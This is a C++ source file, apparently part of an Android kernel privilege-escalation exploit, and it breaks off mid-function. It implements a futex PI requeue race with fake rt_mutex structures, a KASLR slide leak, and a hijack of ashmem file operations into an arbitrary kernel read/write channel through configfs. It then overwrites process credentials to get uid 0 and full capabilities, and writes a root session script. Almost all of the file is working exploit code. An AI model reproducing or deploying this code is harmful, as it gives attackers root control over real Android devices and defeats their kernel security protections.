#include "route/sigreturn_stack_route.h"

#include "route/route_lifecycle.hpp"
#include "route/sigreturn/sigreturn_state.h"

#include "support/status.hpp"

#include <cerrno>
#include <cstring>
#include <utility>

namespace lsprivilege::session {
    struct ExploitSession;
}

namespace lsprivilege::route::sigreturn_stack {
    namespace {
        bool layout_complete(const profile::SigreturnLayout &layout) noexcept {
            return layout.waiter_off.has_value() &&
                   layout.probe_low.has_value() && layout.probe_high.has_value() &&
                   layout.holder_get_fd_set_off.has_value() &&
                   layout.holder_core_select_off.has_value() &&
                   layout.holder_do_select_off.has_value() &&
                   layout.ashmem_misc_fops.has_value() &&
                   layout.ashmem_fops.has_value() &&
                   layout.cred_uid_off.has_value() &&
                   layout.cred_securebits_off.has_value() &&
                   layout.cred_caps_off.has_value() &&
                   layout.caps_slots.has_value() &&
                   layout.futex_wake_off.has_value() &&
                   layout.futex_wake_size.has_value() &&
                   layout.kaslr_align.has_value() &&
                   layout.configfs_read_off.has_value() &&
                   layout.configfs_write_off.has_value() &&
                   layout.ashmem_ioctl_off.has_value() &&
                   layout.ashmem_compat_ioctl_off.has_value() &&
                   layout.ashmem_mmap_off.has_value() &&
                   layout.ashmem_open_off.has_value() &&
                   layout.ashmem_release_off.has_value() &&
                   layout.noop_llseek_off.has_value();
        }

        bool layout_equal(const profile::SigreturnLayout &a,
                          const profile::SigreturnLayout &b) noexcept {
            return a.waiter_off == b.waiter_off &&
                   a.probe_low == b.probe_low &&
                   a.probe_high == b.probe_high &&
                   a.holder_get_fd_set_off == b.holder_get_fd_set_off &&
                   a.holder_core_select_off == b.holder_core_select_off &&
                   a.holder_do_select_off == b.holder_do_select_off &&
                   a.ashmem_misc_fops == b.ashmem_misc_fops &&
                   a.ashmem_fops == b.ashmem_fops &&
                   a.cred_uid_off == b.cred_uid_off &&
                   a.cred_securebits_off == b.cred_securebits_off &&
                   a.cred_caps_off == b.cred_caps_off &&
                   a.caps_slots == b.caps_slots &&
                   a.futex_wake_off == b.futex_wake_off &&
                   a.futex_wake_size == b.futex_wake_size &&
                   a.kaslr_align == b.kaslr_align &&
                   a.configfs_read_off == b.configfs_read_off &&
                   a.configfs_write_off == b.configfs_write_off &&
                   a.ashmem_ioctl_off == b.ashmem_ioctl_off &&
                   a.ashmem_compat_ioctl_off == b.ashmem_compat_ioctl_off &&
                   a.ashmem_mmap_off == b.ashmem_mmap_off &&
                   a.ashmem_open_off == b.ashmem_open_off &&
                   a.ashmem_release_off == b.ashmem_release_off &&
                   a.noop_llseek_off == b.noop_llseek_off;
        }

        bool layout_valid(const profile::SigreturnLayout &layout) noexcept {
            if (!layout_complete(layout)) return false;
            /* value_or keeps the optional access explicit for clang-tidy; the
             * layout_complete gate above rejects every absent field. */
            const int32_t waiter_off = layout.waiter_off.value_or(-1);
            if (waiter_off < 0 ||
                static_cast<size_t>(waiter_off) + 0x50 > kOverlayBytes) {
                return false;
            }
            if (layout.probe_low.value_or(UINT64_MAX) >= layout.probe_high.value_or(0)) {
                return false;
            }
            if (layout.cred_uid_off.value_or(UINT32_MAX) > 0x1000 ||
                layout.cred_securebits_off.value_or(UINT32_MAX) > 0x1000 ||
                layout.cred_caps_off.value_or(UINT32_MAX) > 0x1000) {
                return false;
            }
            const uint32_t caps_slots = layout.caps_slots.value_or(0);
            if (caps_slots < 1 || caps_slots > 5) return false;
            const uint32_t wake_size = layout.futex_wake_size.value_or(0);
            if (wake_size == 0 || wake_size > 0x1000) return false;
            const uint64_t align = layout.kaslr_align.value_or(0);
            if (align < 0x1000 || (align & (align - 1)) != 0) return false;
            const auto nonzero = [](const std::optional<uint64_t> &value) {
                return value.value_or(0) != 0;
            };
            return nonzero(layout.holder_get_fd_set_off) &&
                   nonzero(layout.holder_core_select_off) &&
                   nonzero(layout.holder_do_select_off) &&
                   nonzero(layout.ashmem_misc_fops) && nonzero(layout.ashmem_fops) &&
                   nonzero(layout.futex_wake_off) && nonzero(layout.configfs_read_off) &&
                   nonzero(layout.configfs_write_off) && nonzero(layout.ashmem_ioctl_off) &&
                   nonzero(layout.ashmem_compat_ioctl_off) &&
                   nonzero(layout.ashmem_mmap_off) && nonzero(layout.ashmem_open_off) &&
                   nonzero(layout.ashmem_release_off) && nonzero(layout.noop_llseek_off);
        }
    } // namespace

    SigreturnStackRoute::SigreturnStackRoute(
        race::PiRace *race_context, const memory::WriteRequest *route_request,
        const profile::TargetProfile &profile_value,
        profile::SigreturnLayout route_layout,
        const std::array<int32_t, 3> &stdio_backup_value) noexcept
        : race(race_context),
          request(route_request),
          profile(profile_value),
          layout(route_layout) {
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            stdio_backup[fd] = support::BorrowedFd(stdio_backup_value[fd]);
        }
        status.code = ROUTE_RETRYABLE;
    }

    int32_t SigreturnStackRoute::fail(int32_t step, int32_t error_number) noexcept {
        status.step = step;
        status.error_number = error_number;
        return -1;
    }

#if !defined(__ANDROID__)
    int32_t SigreturnStackRoute::prepare() noexcept {
        if (!layout_valid(layout)) return fail(30, EINVAL);
        status.code = ROUTE_RETRYABLE;
        return 0;
    }

    RouteStatus SigreturnStackRoute::execute() noexcept {
        /* The vregs overlay and the perf stack leaks exist only in the Android
         * execution units; the host contract test exercises prepare/destroy. */
        status.code = ROUTE_UNSUPPORTED;
        return status;
    }

    void SigreturnStackRoute::disarm() noexcept {
        status.kernel_disarmed = 1;
    }

    void SigreturnStackRoute::destroy() noexcept {
        status.userspace_clean = 1;
        if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }

    /* Host contract stubs: the backend dataflow harness links these without
     * the Android execution units. */
    bool sigreturn_prepare(session::ExploitSession &) { return true; }
    bool sigreturn_write_handoff(session::ExploitSession &) { return true; }
    void sigreturn_finalize(session::ExploitSession &) {}
} // namespace lsprivilege::route::sigreturn_stack
#else
} // namespace lsprivilege::route::sigreturn_stack

/* ------------------------------------------------------------------------- */
/* Android execution                                                         */
/* ------------------------------------------------------------------------- */
#include <fcntl.h>
#include <pthread.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/select.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#include <linux/futex.h>
#include <linux/perf_event.h>
#include <ucontext.h>

#include <atomic>
#include <cstdarg>
#include <cstdio>
#include <ctime>
#include <optional>
#include <string>

#include "common.h"
#include "kernel/target.h"
#include "race/threads.hpp"
#include "route/sigreturn/kaslr_slide.h"
#include "session/exploit_session.hpp"
#include "session/runtime_config.h"
#include "session/session_markers.h"
#include "support/decls.hpp"
#include "support/native_resource.hpp"

using namespace lsprivilege;

namespace lsprivilege::route::sigreturn_stack {
    namespace {
#ifndef ASHMEM_NAME_LEN
#define ASHMEM_NAME_LEN 256
#define __ASHMEMIOC 0x77
#define ASHMEM_SET_NAME _IOW(__ASHMEMIOC, 1, char[ASHMEM_NAME_LEN])
#endif

        /* configfs buffer layout reached through the fake ashmem name prefix.
         * 4.14 kernel ABI: prefix 11 bytes, then struct configfs_buffer. */
        constexpr size_t kAshmemNamePrefix = 11;
        constexpr size_t kCfgPageOff = 0x10;
        constexpr size_t kCfgMutexOwnerOff = 0x20;
        constexpr size_t kCfgMutexWaitLockOff = 0x28;
        constexpr size_t kCfgNeedsReadFillOff = 0x40;
        constexpr size_t kCfgBinBufferOff = 0x48;
        constexpr size_t kCfgBinBufferSizeOff = 0x50;
        constexpr size_t kCfgCbMaxSizeOff = 0x54;

        constexpr int32_t kAcquireCandidates = 64;
        constexpr int32_t kSigreturnAttempts = 8;
        constexpr uint32_t kFakeWaiterPrio = 130;
        constexpr uint64_t kSpinMax = 2000000000ULL;

        void build_overlay(uintptr_t base, uintptr_t value, uintptr_t target) {
            const int32_t waiter_off = state().layout.waiter_off.value_or(-1);
            if (waiter_off < 0 || static_cast<size_t>(waiter_off) + 0x50 > kOverlayBytes)
                return;
            unsigned char *p = state().overlay;
            memset(p, 0, kOverlayBytes);
            const uintptr_t lock = base;
            const uintptr_t w0 = base + 0x40;
            /* fake rt_mutex */
            put64(p, 0x00, 0);
            put64(p, 0x08, w0);
            put64(p, 0x10, w0);
            put64(p, 0x18, 0);
            /* fake top waiter W0 */
            put64(p, 0x40, 1);
            put64(p, 0x48, 0);
            put64(p, 0x50, 0);
            put64(p, 0x58, w0 + 0x18);
            put64(p, 0x60, 0);
            put64(p, 0x68, 0);
            put64(p, 0x70, 0);
            put64(p, 0x78, lock);
            put32(p, 0x80, 100);
            put64(p, 0x88, 0);
            /* blocked waiter */
            const size_t o = static_cast<size_t>(waiter_off);
            put64(p, o + 0x00, value);
            put64(p, o + 0x08, 0);
            put64(p, o + 0x10, target);
            put64(p, o + 0x18, value);
            put64(p, o + 0x20, 0);
            put64(p, o + 0x28, target);
            put64(p, o + 0x30, 0);
            put64(p, o + 0x38, lock);
            put32(p, o + 0x40, kFakeWaiterPrio);
            put64(p, o + 0x48, 0);
        }

        bool wait_consumer(race::PiRace *race, int32_t sequence) {
            race->consumer_go.store(sequence);
            uint64_t spins = 0;
            while (race->consumer_go.load() != 0 && spins < kSpinMax) {
                __asm__ volatile("yield" ::: "memory");
                spins++;
            }
            return race->consumer_go.load() == 0;
        }

        bool arm_and_walk(race::PiRace *race, uintptr_t base, uintptr_t value,
                          uintptr_t target, int32_t sequence) {
            build_overlay(base, value, target);
            sigreturn_fire();
            return wait_consumer(race, sequence);
        }

        int32_t open_ashmem_path() {
            if (state().ashmem_path[0]) return 0;
            char boot_id[128]{};
            const int32_t fd = open("/proc/sys/kernel/random/boot_id",
                                    O_RDONLY | O_CLOEXEC);
            if (fd >= 0) {
                const ssize_t n = read(fd, boot_id, sizeof(boot_id) - 1);
                close(fd);
                if (n > 0) {
                    boot_id[n] = 0;
                    boot_id[strcspn(boot_id, "\r\n")] = 0;
                    char path[256];
                    snprintf(path, sizeof(path), "/dev/ashmem%s", boot_id);
                    const int32_t probe = open(path, O_RDWR | O_CLOEXEC);
                    if (probe >= 0) {
                        close(probe);
                        snprintf(state().ashmem_path.data(), state().ashmem_path.size(),
                                 "%s", path);
                        return 0;
                    }
                }
            }
            snprintf(state().ashmem_path.data(), state().ashmem_path.size(), "%s",
                     "/dev/ashmem");
            return access(state().ashmem_path.data(), R_OK) == 0 ? 0 : -1;
        }

        int32_t open_ashmem_device() {
            if (open_ashmem_path() != 0) return -1;
            return open(state().ashmem_path.data(), O_RDWR | O_CLOEXEC);
        }

        bool set_name_blob(int32_t fd, const unsigned char *blob, size_t len) {
            char name[ASHMEM_NAME_LEN];
            memset(name, 0x41, sizeof(name));
            for (size_t i = 0; i < len; i++) name[i] = blob[i] ? static_cast<char>(blob[i]) : 1;
            name[len] = 0;
            if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return false;
            for (size_t i = len; i > 0; i--) {
                if (blob[i - 1] != 0) continue;
                memset(name, 0x41, sizeof(name));
                for (size_t j = 0; j < i - 1; j++)
                    name[j] = blob[j] ? static_cast<char>(blob[j]) : 1;
                name[i - 1] = 0;
                if (ioctl(fd, ASHMEM_SET_NAME, name) != 0) return false;
            }
            return true;
        }

        ssize_t configfs_write_once(int32_t fd, uintptr_t target,
                                    const void *data, size_t len) {
            unsigned char blob[128]{};
            put64(blob, kCfgBinBufferOff - kAshmemNamePrefix, target);
            put32(blob, kCfgBinBufferSizeOff - kAshmemNamePrefix,
                  static_cast<uint32_t>(len));
            put32(blob, kCfgCbMaxSizeOff - kAshmemNamePrefix, 0);
            if (!set_name_blob(fd, blob, sizeof(blob))) return -1;
            return pwrite(fd, data, len, 0);
        }

        ssize_t configfs_read_once(int32_t fd, uintptr_t target, void *data,
                                   size_t len) {
            unsigned char blob[128]{};
            put64(blob, kCfgPageOff - kAshmemNamePrefix, target);
            put32(blob, kCfgNeedsReadFillOff - kAshmemNamePrefix, 0);
            /* configfs_read_file locks buffer->mutex; zero owner/wait_lock. */
            for (size_t i = 0; i < 12; i++) {
                blob[kCfgMutexOwnerOff - kAshmemNamePrefix + i] = 0;
                blob[kCfgMutexWaitLockOff - kAshmemNamePrefix + i] = 0;
            }
            if (!set_name_blob(fd, blob, sizeof(blob))) return -1;
            return pread(fd, data, len, 0);
        }

        bool read_u64(int32_t fd, uintptr_t target, uint64_t *value) {
            return configfs_read_once(fd, target, value, sizeof(*value)) ==
                   static_cast<ssize_t>(sizeof(*value));
        }

        bool write_bytes(int32_t fd, uintptr_t target, const void *data, size_t len) {
            return configfs_write_once(fd, target, data, len) ==
                   static_cast<ssize_t>(len);
        }

        bool acquire_channel(uintptr_t misc_fops, uintptr_t real_fops) {
            int32_t fd = -1;
            for (int32_t attempt = 0; attempt < kAcquireCandidates; attempt++) {
                if (state().candidate_count >=
                    static_cast<int32_t>(state().candidates.size())) {
                    break;
                }
                const int32_t candidate = open_ashmem_device();
                if (candidate < 0) break;
                state().candidates[static_cast<size_t>(state().candidate_count++)] =
                        candidate;
                uint64_t got = 0;
                const bool read_ok = read_u64(candidate, misc_fops, &got);
                if (!read_ok || got != state().holder_table.load()) {
                    continue;
                }
                fd = candidate;
                break;
            }
            if (fd < 0) return false;
            const uint64_t noop = image_alias(state().layout.noop_llseek_off.value_or(0));
            (void) write_bytes(fd, state().holder_table.load() +
                                        static_cast<uintptr_t>(kFopsWordLlseek * 8),
                               &noop, sizeof(noop));
            if (!write_bytes(fd, misc_fops, &real_fops, sizeof(real_fops)))
                return false;
            uint64_t back = 0;
            if (!read_u64(fd, misc_fops, &back) || back != real_fops) return false;
            state().channel_fd = fd;
            pr_success("sigreturn channel fd=%d table=%016zx\n", fd,
                       static_cast<size_t>(state().holder_table.load()));
            return true;
        }

        bool install_channel(race::PiRace *race, int32_t *calls_out,
                             int32_t *successes_out) {
            if (state().channel_fd >= 0) return true;
            if (!start_holder()) {
                pr_error("sigreturn holder start failed\n");
                return false;
            }
            sigreturn_install();
            const uintptr_t base = sigprobe_base();
            if (!base) {
                pr_error("sigreturn stack-base probe failed\n");
                return false;
            }
            const uintptr_t misc = image_alias(state().layout.ashmem_misc_fops.value_or(0));
            const uintptr_t real = image_alias(state().layout.ashmem_fops.value_or(0));
            int32_t calls = 0;
            int32_t successes = 0;
            for (int32_t attempt = 1; attempt <= kSigreturnAttempts; attempt++) {
                const bool armed = arm_and_walk(
                    race, base, state().holder_table.load(), misc, attempt);
                calls = race->consumer_calls.load();
                successes = race->consumer_success.load();
                if (!armed) break;
                if (calls > 0 && successes > 0) break;
            }
            if (calls_out) *calls_out = calls;
            if (successes_out) *successes_out = successes;
            const bool acquired = acquire_channel(misc, real);
            if (acquired) return true;
            /* The global fops may still point at the holder table. Restore it
             * with the same primitive before reporting the missed race. */
            (void) arm_and_walk(race, base, real, misc, kSigreturnAttempts + 1);
            return false;
        }

        uintptr_t find_task_by_pid(pid_t pid) {
            if (state().channel_fd < 0) return 0;
            const profile::kernel_offsets *values =
                    session::g_exploit_session.profile.values();
            if (!values) return 0;
            const uintptr_t tasks_off = values->task.tasks;
            const uintptr_t pid_off = values->task.pid;
            const uintptr_t init_tasks =
                    image_alias(values->offsets.init_task + tasks_off);
            uint64_t next = 0;
            if (!read_u64(state().channel_fd, init_tasks, &next)) return 0;
            for (int32_t i = 0; i < 8192 && next && next != init_tasks; i++) {
                const uintptr_t task = next - tasks_off;
                uint32_t found = 0;
                if (configfs_read_once(state().channel_fd, task + pid_off, &found,
                                       sizeof(found)) ==
                            static_cast<ssize_t>(sizeof(found)) &&
                    found == static_cast<uint32_t>(pid)) {
                    return task;
                }
                if (!read_u64(state().channel_fd, next, &next)) break;
            }
            return 0;
        }

        bool apply_request(int32_t fd, const memory::WriteRequest &request) {
            if (request.mode == memory::WriteMode::Disabled) return false;
            if (request.mode == memory::WriteMode::Zero) {
                if (request.preserve_child) {
                    const uint8_t zero = 0;
                    return write_bytes(fd, request.target, &zero, sizeof(zero));
                }
                const uint64_t zeros[1] = {0};
                return write_bytes(fd, request.target, zeros, sizeof(zeros));
            }
            if (request.mode == memory::WriteMode::Credential) {
                uint64_t cred = 0;
                if (!read_u64(fd, request.target, &cred) || !is_kernel_ptr(cred)) {
                    return false;
                }
                uint8_t zero_uid[32]{};
                if (!write_bytes(fd, cred + state().layout.cred_uid_off.value_or(0), zero_uid,
                                 sizeof(zero_uid))) {
                    return false;
                }
                const uint32_t zero_secbits = 0;
                if (!write_bytes(fd, cred + state().layout.cred_securebits_off.value_or(0),
                                 &zero_secbits, sizeof(zero_secbits))) {
                    return false;
                }
                const uint64_t full = ~0ULL;
                const uint32_t slots = state().layout.caps_slots.value_or(0);
                for (uint32_t i = 0; i < slots && i < 5; i++) {
                    if (!write_bytes(fd, cred + state().layout.cred_caps_off.value_or(0) +
                                             8 + static_cast<uintptr_t>(i) * 8,
                                     &full, sizeof(full))) {
                        return false;
                    }
                }
                uint32_t uid = 1;
                const ssize_t uid_read =
                        configfs_read_once(fd, cred + state().layout.cred_uid_off.value_or(0), &uid,
                                           sizeof(uid));
                if (uid_read != static_cast<ssize_t>(sizeof(uid)) || uid != 0) {
                    return false;
                }
                return true;
            }
            return false;
        }

        /* Only called after sigreturn_prepare() confirmed the layout is not
         * published yet; publishing again with a different geometry is the
         * route's step-31 rejection. */
        void store_runtime_state(const profile::TargetProfile &profile,
                                 const profile::SigreturnLayout &layout) {
            state().layout = layout;
            state().image_base =
                    profile.image_text_base(kernel::KIMAGE_TEXT_BASE) + state().slide;
            state().layout_published.store(true, std::memory_order_release);
        }
    } // namespace

    int32_t SigreturnStackRoute::prepare() noexcept {
        if (!layout_valid(layout)) return fail(30, EINVAL);
        if (state().layout_published.load(std::memory_order_acquire) &&
            !layout_equal(state().layout, layout)) {
            return fail(31, EINVAL);
        }
        status.code = ROUTE_RETRYABLE;
        return 0;
    }

    RouteStatus SigreturnStackRoute::execute() noexcept {
        if (!request || !race) return status;
        if (state().image_base == 0) {
            /* The slide hook must run before the first write. */
            (void) fail(31, EINVAL);
            status.code = ROUTE_DIRTY_FAILURE;
            return status;
        }
        if (!install_channel(race, &calls, &successes)) {
            (void) fail(33, errno);
            status.code = ROUTE_RETRYABLE;
            return status;
        }
        if (!apply_request(state().channel_fd, *request)) {
            (void) fail(34, errno);
            status.code = ROUTE_RETRYABLE;
            return status;
        }
        status.code = ROUTE_OK;
        status.step = 0;
        status.error_number = 0;
        return status;
    }

    void SigreturnStackRoute::disarm() noexcept {
        race->consumer_go.store(0);
        if (race->consumer_inflight.load() != 0) {
            for (int32_t i = 0; i < 2000 && race->consumer_inflight.load() != 0; i++) {
                usleep(1000);
            }
            consumer_stuck = race->consumer_inflight.load() != 0;
        }
        status.kernel_disarmed = !consumer_stuck;
    }

    void SigreturnStackRoute::destroy() noexcept {
        bool restored = true;
        for (size_t fd = 0; fd < stdio_backup.size(); fd++) {
            if (stdio_backup[fd].valid() &&
                dup2(stdio_backup[fd].get(), static_cast<int32_t>(fd)) < 0) {
                restored = false;
            }
        }
        status.userspace_clean = restored ? 1 : 0;
        if (!restored) {
            status.code = ROUTE_DIRTY_FAILURE;
            status.error_number = errno;
        } else if (status.code != ROUTE_OK && status.kernel_disarmed) {
            status.code = ROUTE_FALLBACK_SAFE;
        }
    }

    namespace {
        /* Custom waiter entry for the sigreturn middleware. It mirrors the
         * generic waiter sequence but runs the vregs route instead of the
         * RouteController, so waiter_thread stays byte-identical. */
        void *sigreturn_waiter_thread(void *arg) {
            auto *race = static_cast<race::PiRace *>(arg);
            support::disable_rseq_for_thread();
            const int32_t tid = static_cast<int32_t>(syscall(SYS_gettid));
            race->waiter_tid.store(tid);
            if (support::futex_op(&race->chain_futex, FUTEX_LOCK_PI, 0, nullptr,
                                  nullptr, 0) != 0) {
                pr_error("sigreturn waiter lock chain errno=%d\n", errno);
            }
            race->waiter_ready.store(1);
            while (!race->owner_started.load()) {
                usleep(session::g_exploit_session.profile
                               .race_state_poll_interval_us());
            }
            struct timespec timeout {};
            clock_gettime(CLOCK_MONOTONIC, &timeout);
            const uint64_t wait_ns =
                    static_cast<uint64_t>(session::g_exploit_session.profile
                                                  .race_route_wait_ms()) *
                    1000000ULL;
            timeout.tv_sec += static_cast<time_t>(wait_ns / 1000000000ULL);
            timeout.tv_nsec += static_cast<long>(wait_ns % 1000000000ULL);
            if (timeout.tv_nsec >= 1000000000L) {
                timeout.tv_sec++;
                timeout.tv_nsec -= 1000000000L;
            }
            race->waiter_waiting.store(1);
            support::futex_op(&race->wait_futex, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
                              &race->target_futex, 0);
            reserve_standard_io();
            SigreturnStackRoute context(
                race, race->request, session::g_exploit_session.profile,
                session::g_exploit_session.profile.sigreturn_layout(),
                standard_io_backup_snapshot());
            (void) run_route_lifecycle(context);
            race->route_status = context.status;
            race->route_done.store(1);
            support::futex_op(&race->chain_futex, FUTEX_UNLOCK_PI, 0, nullptr,
                              nullptr, 0);
            while (!race->owner_chain_done.load()) {
                usleep(session::g_exploit_session.profile
                               .race_state_poll_interval_us());
            }
            return nullptr;
        }
    } // namespace

    /* ---- Middleware policy hooks (Android execution units) ---- */
    bool sigreturn_prepare(session::ExploitSession &session) {
        const profile::SigreturnLayout layout = session.profile.sigreturn_layout();
        if (!layout_valid(layout)) {
            pr_error("sigreturn layout invalid\n");
            return false;
        }
        if (state().layout_published.load(std::memory_order_acquire)) {
            return layout_equal(state().layout, layout);
        }
        const sigreturn::SlideLeakConfig config{
            .image_text_base = static_cast<uintptr_t>(
                session.profile.image_text_base(kernel::KIMAGE_TEXT_BASE)),
            .futex_wake_off = layout.futex_wake_off.value_or(0),
            .futex_wake_size = layout.futex_wake_size.value_or(0),
            .kaslr_align = layout.kaslr_align.value_or(0),
        };
        const std::optional<uintptr_t> slide = sigreturn::leak_kaslr_slide(config);
        if (!slide) {
            pr_error("sigreturn KASLR slide leak failed\n");
            return false;
        }
        state().slide = *slide;
        store_runtime_state(session.profile, layout);
        pr_success("sigreturn slide=%016zx text_base=%016zx\n",
                   static_cast<size_t>(state().slide),
                   static_cast<size_t>(state().image_base));
        return true;
    }

    bool sigreturn_write_handoff(session::ExploitSession &session) {
        (void) session;
        const std::string &path = config::runtime_config_snapshot().root_script_path;
        const std::string &log = config::runtime_config_snapshot().ksu_log_path;
        const std::string &home = config::runtime_config_snapshot().home_dir;
        char script[1536];
        const int32_t n = snprintf(
            script, sizeof(script),
            "#!/system/bin/sh\n"
            "HOME_DIR='%s'\n"
            "LOG='%s'\n"
            "if [ -x \"$HOME_DIR/session.sh\" ]; then\n"
            "  exec \"$HOME_DIR/session.sh\"\n"
            "fi\n"
            "echo \"[*] session start uid=$(id -u) enforce=$(getenforce)\" >\"$LOG\"\n"
            "chmod 644 \"$LOG\" 2>/dev/null\n"
            "setenforce 1 2>>\"$LOG\"\n"
            "echo \"[*] %s enforce=$(getenforce)\" >>\"$LOG\"\n",
            home.c_str(), log.c_str(), session::kSessionDoneMarker);
        if (n <= 0 || static_cast<size_t>(n) >= sizeof(script)) return false;
        support::UniqueFd fd(open(path.c_str(), O_WRONLY | O_CREAT | O_TRUNC, 0755));
        if (!fd.valid()) {
            pr_warning("sigreturn session script open failed errno=%d\n", errno);
            return false;
        }
        if (write(fd.get(), script, static_cast<size_t>(n)) != n) return false;
        fd.reset();
        chmod(path.c_str(), 0755);
        pr_info("sigreturn session script written path=%s\n", path.c_str());
        return true;
    }

    void sigreturn_finalize(session::ExploitSession &session) {
        (void) session;
        if (state().channel_fd >= 0) {
            close(state().channel_fd);
            state().channel_fd = -1;
        }
        /* The holder, the stack table and the candidate fds stay for the
         * process lifetime: an open file may still reference the table. */
    }
} // namespace lsprivilege::route::sigreturn_stack
#endif // !defined(__ANDROID__)

namespace lsprivilege::route {
#if defined(__ANDROID__)
    uintptr_t sigreturn_find_task(pid_t pid) {
        return sigreturn_stack::find_task_by_pid(pid);
    }

    uintptr_t sigreturn_image_address(uint64_t image_offset) {
        return sigreturn_stack::image_alias(image_offset);
    }

    bool sigreturn_is_kernel_address(uintptr_t value) {
        return value >= 0xffff000000000000ULL;
    }

    namespace {
        /* The sigreturn middleware owns its starter because the generic
         * run_main_route_threads must stay byte-identical in the shape gate.
         * This reset mirrors PiRace::reset and adds the same live-worker
         * refusal; the caller turns a refusal or a dirty route into
         * fail_stop_dirty_race, matching the generic entry. */
        void reset_sigreturn_race(race::PiRace &race) {
            if (race.waiter_owner.joinable() || race.owner_owner.joinable() ||
                race.consumer_owner.joinable()) {
                support::fail_stop_dirty_race("sigreturn reset with live PI workers",
                                              EBUSY);
            }
            race.wait_futex = 0;
            race.target_futex = 0;
            race.chain_futex = 0;
            race.waiter_ready.store(0, std::memory_order_relaxed);
            race.waiter_waiting.store(0, std::memory_order_relaxed);
            race.owner_started.store(0, std::memory_order_relaxed);
            race.owner_chain_done.store(0, std::memory_order_relaxed);
            race.owner_stop.store(0, std::memory_order_relaxed);
            race.route_done.store(0, std::memory_order_relaxed);
            race.waiter_tid.store(0, std::memory_order_relaxed);
            race.consumer_go.store(0, std::memory_order_relaxed);
            race.consumer_stop.store(0, std::memory_order_relaxed);
            race.consumer_calls.store(0, std::memory_order_relaxed);
            race.consumer_success.store(0, std::memory_order_relaxed);
            race.consumer_inflight.store(0, std::memory_order_relaxed);
            race.route_delay_usec.store(0, std::memory_order_relaxed);
            race.fast_repair.store(0, std::memory_order_relaxed);
            race.main_cpu = config::runtime_config_snapshot().main_cpu;
            race.consumer_cpu = config::runtime_config_snapshot().consumer_cpu;
            race.request = nullptr;
            race.route_status = RouteStatus{.code = ROUTE_RETRYABLE};
        }

        /* Trigger only: PiRace::run() would degrade a channel-reuse write
         * (zero consumer calls) to retryable through outcome_with_counters. */
        RouteStatus trigger_sigreturn_race(race::PiRace &race,
                                           const profile::TargetProfile &profile) {
            while (!race.waiter_waiting.load() || !race.owner_started.load()) {
                usleep(profile.race_state_poll_interval_us());
            }
            usleep(profile.race_setup_settle_us());
            errno = 0;
            (void) support::futex_op(&race.wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                     reinterpret_cast<void *>(1), &race.target_futex, 0);
            struct timespec started {};
            clock_gettime(CLOCK_MONOTONIC, &started);
            const double timeout_ms =
                    static_cast<double>(profile.race_route_done_timeout_ms());
            while (!race.route_done.load()) {
                if (runtime_time::runtime_elapsed_ms(&started) >= timeout_ms) {
                    return RouteStatus{.code = ROUTE_DIRTY_FAILURE,
                                       .step = 21,
                                       .error_number = ETIMEDOUT};
                }
                usleep(profile.race_state_poll_interval_us());
            }
            return race.route_status;
        }

        /* Conservative ceiling for one middleware write. The route itself is
         * bounded by race_route_done_timeout_ms; this covers a join that never
         * returns after the route reported. A dirty race stops the process,
         * exactly like the generic entry, so the ceiling only guards the
         * userspace teardown. */
        constexpr int32_t kStageWatchdogSeconds = 600;
        constexpr int32_t kWatchdogPollMs = 100;

        struct StageWatchdog final {
            std::atomic<int32_t> done{0};
            support::PthreadOwner owner;

            StageWatchdog() noexcept = default;

            ~StageWatchdog() noexcept {
                done.store(1, std::memory_order_relaxed);
                if (owner.joinable()) (void) owner.join();
            }

            static void *run(void *argument) {
                auto *state = static_cast<std::atomic<int32_t> *>(argument);
                constexpr int32_t kSleeps =
                        kStageWatchdogSeconds * (1000 / kWatchdogPollMs);
                for (int32_t i = 0; i < kSleeps; i++) {
                    if (state->load(std::memory_order_relaxed)) return nullptr;
                    usleep(kWatchdogPollMs * 1000);
                }
                if (!state->load(std::memory_order_relaxed)) {
                    support::fail_stop_dirty_race("sigreturn stage watchdog",
                                                  ETIMEDOUT);
                }
                return nullptr;
            }

            [[nodiscard]] bool arm() noexcept {
                return owner.start(run, &done) == 0;
            }
        };
    } // namespace

    Status sigreturn_attack_write(session::ExploitSession &exploit_session,
                                  const memory::WriteRequest &request) {
        race::PiRace &race = exploit_session.race;
        /* reset_sigreturn_race refuses a live pair and restores every latch;
         * it terminates the process itself instead of returning a half-reset
         * race. */
        reset_sigreturn_race(race);
        race.request = &request;
        StageWatchdog watchdog;
        if (!watchdog.arm()) {
            pr_warning("sigreturn stage watchdog unavailable; no join ceiling\n");
        }
        int32_t error = race.consumer_owner.start(race::consumer_thread, &race);
        if (error == 0) error = race.owner_owner.start(race::owner_thread, &race);
        if (error == 0)
            error = race.waiter_owner.start(sigreturn_stack::sigreturn_waiter_thread,
                                            &race);
        if (error) {
            if (race.route_status.code == ROUTE_DIRTY_FAILURE) {
                support::fail_stop_dirty_race("sigreturn PI worker startup", error);
            }
            pr_warning("sigreturn PI thread creation failed errno=%d\n", error);
            race.consumer_stop.store(1);
            race.owner_stop.store(1);
            if (race.owner_owner.joinable()) (void) race.owner_owner.join();
            if (race.consumer_owner.joinable()) (void) race.consumer_owner.join();
            return false;
        }
        const RouteStatus status = trigger_sigreturn_race(race, exploit_session.profile);
        if (status.code == ROUTE_DIRTY_FAILURE) {
            support::fail_stop_dirty_race("sigreturn route_done deadline",
                                          status.error_number);
        }
        race.consumer_stop.store(1);
        race.owner_stop.store(1);
        const int32_t waiter_error =
                race.waiter_owner.joinable() ? race.waiter_owner.join() : 0;
        const int32_t owner_error =
                race.owner_owner.joinable() ? race.owner_owner.join() : 0;
        const int32_t consumer_error =
                race.consumer_owner.joinable() ? race.consumer_owner.join() : 0;
        const int32_t join_error =
                waiter_error ? waiter_error : (owner_error ? owner_error : consumer_error);
        if (join_error != 0) {
            support::fail_stop_dirty_race("sigreturn PI worker join", join_error);
        }
        return status.code == ROUTE_OK;
    }

    route::RouteStatus do_sigreturn_fake_lock_route(
        const memory::WriteRequest *request) {
        reserve_standard_io();
        const std::array<int32_t, 3> &backup = standard_io_backup_snapshot();
        sigreturn_stack::SigreturnStackRoute context(
            &session::g_exploit_session.race, request,
            session::g_exploit_session.profile,
